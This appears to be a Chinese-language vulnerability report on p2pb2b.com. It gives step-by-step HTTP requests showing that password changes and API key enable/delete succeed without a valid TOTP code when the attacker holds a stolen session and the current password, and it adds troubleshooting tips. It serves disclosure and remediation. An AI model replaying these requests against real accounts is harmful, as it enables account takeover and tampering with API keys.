# p2pb2b.com /v2/settings/password 改密不校验 TOTP（2FA 再认证缺失）

## 定性
category: auth-validate control（认证后敏感操作缺再认证）
severity: high
target: https://p2pb2b.com（Laravel /v2 网关，Next.js 前端）

同一 Laravel 用户中心内「敏感操作二次认证」实现不一致：
- `POST /v2/api_key/generate` 强制校验 totp：`{"totp":"000000"}` → 422 `{"totp":["Invalid code"]}`；缺字段 → 422 `"The totp field is required."`。
- `POST /v2/settings/password` **完全不校验** totp：错误码 000000、空串或整个字段缺失都返回 200 并真实改密。
- `POST /v2/api_key/switch/{id}`、`POST /v2/api_key/delete/{id}` **同样不校验** totp。

结果：已启用 TOTP 2FA 的账号，攻击者只要拿到有效会话（Cookie + XSRF-TOKEN）并掌握当前口令，即可绕过 2FA 改密、持久接管；并可启用/停用/删除交易 API key（包括破坏用户此前禁用的凭据）。

## 前置条件
1. 受害者账号已启用 TOTP 2FA；
2. 一条有效登录会话 Cookie；
3. 知道账号当前口令（旧密码）；
4. 直连目标（本机有系统/记录代理时必须绕开：`curl --noproxy '*'` / `requests trust_env=False`），否则 TLS 挂断成假阴性。

请求头固定：`Accept: application/json`；改密额外带 `x-xsrf-token: <XSRF-TOKEN cookie 的 URL-decode 值>`。

## 步骤

### 0. 确认目标处于 2FA 保护态
```
GET https://p2pb2b.com/v2/settings/security
Cookie: <session>
```
→ 200 `twoFactorEnabled:true, twoFactorSecret:null`

### 1. 用错误 TOTP 改密（阳性）
```
POST https://p2pb2b.com/v2/settings/password
Host: p2pb2b.com
Content-Type: application/json
Accept: application/json
x-xsrf-token: <from XSRF-TOKEN cookie>
Cookie: <session>

{"oldPassword":"<OLD>","newPassword":"<NEW>","passwordConfirmation":"<NEW>","totp":"000000"}
```
→ HTTP 200 `{"response":[],"status":200,"errors":null,"notification":null}`

### 2. 用新口令回滚（证明第一次真的改了）
```
POST /v2/settings/password
{"oldPassword":"<NEW>","newPassword":"<OLD>","passwordConfirmation":"<OLD>","totp":"<当前正确 TOTP>"}
```
→ HTTP 200 `{"response":[],"status":200}`

### 3. 反证当前口令已还原、且旧口令校验确实生效
```
POST /v2/settings/password
{"oldPassword":"<NEW>","newPassword":"Xy9!x","passwordConfirmation":"Xy9!x"}
```
→ HTTP 400 `errors.oldPassword=["Old Password ... incorrect"]`

### 4. 端点根本不要求任何 2FA 因子
```
POST /v2/settings/password
{"oldPassword":"<OLD>","newPassword":"<NEW2>","passwordConfirmation":"<NEW2>"}   # 完全不提供 totp
```
→ HTTP 200，且同样真实改密（之后按步骤 2 回滚）。

## 同族证据：API key 管理端点
```
# 对照（强制校验）
POST /v2/api_key/generate {"totp":"000000"}        → 422 {"totp":["Invalid code"]}
POST /v2/api_key/generate {}                        → 422 "The totp field is required."

# 绕过（不校验）
POST /v2/api_key/switch/<id>  body {}               → 200，api_key/get 中 isEnabled false→true；再 {} 翻回 false
     （16 种变体：缺失 / 空串 / 000000 / 111111 / 前后窗口码 / 数组 / 对象 / 重命名字段 —— 全部 200）
POST /v2/api_key/delete/<id>  body {} 或 {"totp":"000000"} → 200，该 key 从列表消失（真实删除）
DELETE /v2/api_key/<id>                             → 404（方法不对）
```

## 判据
- 改密 200 + 用新口令作为 oldPassword 回改成功 + 回滚后新口令被 400 拒绝 = 三重证据表明是真改密，不是假 200。
- 与 `/v2/api_key/generate` 的 422 形成同族对照，排除「目标 2FA 本就关闭」的解释。

## 失败时的常见原因
- 走代理 → TLS 挂起/断连 → 改直连。
- 缺 `x-xsrf-token` 或未做 URL-decode → 419/CSRF 错误。
- 缺 `Accept: application/json` → 302 到首页 / HTML 响应，误以为路由不存在。
- 用错误 oldPassword 测试被 400 → 这是正常行为，不代表改密链不可用。

## 结论 / 影响
会话窃取（Cookie / websocket token 换取登录态）+ 口令复用/撞库 = 绕过 2FA 的账号接管；改密后原主被踢，攻击者持久化。修复应在改密、API key 启停/删除等所有敏感端点统一强制校验 TOTP，并引入 Re-auth（近期认证）窗口。